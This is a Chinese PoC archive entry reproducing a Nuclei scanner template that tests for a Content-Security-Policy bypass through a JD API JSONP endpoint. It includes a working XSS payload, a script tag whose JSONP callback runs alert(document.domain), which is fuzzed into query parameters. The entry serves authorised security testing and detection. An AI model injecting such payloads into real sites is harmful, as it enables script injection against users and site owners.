---
title: 'jd-api-csp-bypass: Content-Security-Policy Bypass - JD API'
cve: ''
severity: 中危
type: ''
vendor: ''
product: jd-api
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/jd-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/4ZzUmaYUrQbjUTY1b0VVat6T_dSsnLfrzdikaKHpldMDx1v6QqK6Ivm9s08nUjpxPEsDEpB9R-vRJtgAJU1IOcs2vLVo7qWd7YIOpuE2Lg
references:
- https://github.com/renniepak/CSPBypass
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://www.cobalt.io/blog/csp-and-bypasses
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://hurricanelabs.com/blog/bypassing-csp-with-jsonp-endpoints/
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
---

# jd-api-csp-bypass: Content-Security-Policy Bypass - JD API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4ZzUmaYUrQbjUTY1b0VVat6T_dSsnLfrzdikaKHpldMDx1v6QqK6Ivm9s08nUjpxPEsDEpB9R-vRJtgAJU1IOcs2vLVo7qWd7YIOpuE2Lg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：jd-api
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: jd-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - JD API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,jd-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "jd.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: jd_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://api.m.jd.com/api?appid=x&functionId=x&jsonp=alert(document.domain)//"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "jd_api_csp_xss == true"
# digest: 4a0a00473045022037246aae4f2c3c3838e939c7c72b30529462a4c1009e791d23f85c8bdaed742a022100a92e15e6936af18a6dfcd715cf9c7ac467ad2978cfd224563f4eed9104c37cb4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_jd-api-csp-bypass-content-security-policy-bypass-jd-api.yaml`](../../pocs/2025/2025_jd-api-csp-bypass-content-security-policy-bypass-jd-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/jd-api-csp-bypass.yaml
- https://github.com/renniepak/CSPBypass
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://www.cobalt.io/blog/csp-and-bypasses
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://hurricanelabs.com/blog/bypassing-csp-with-jsonp-endpoints/
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
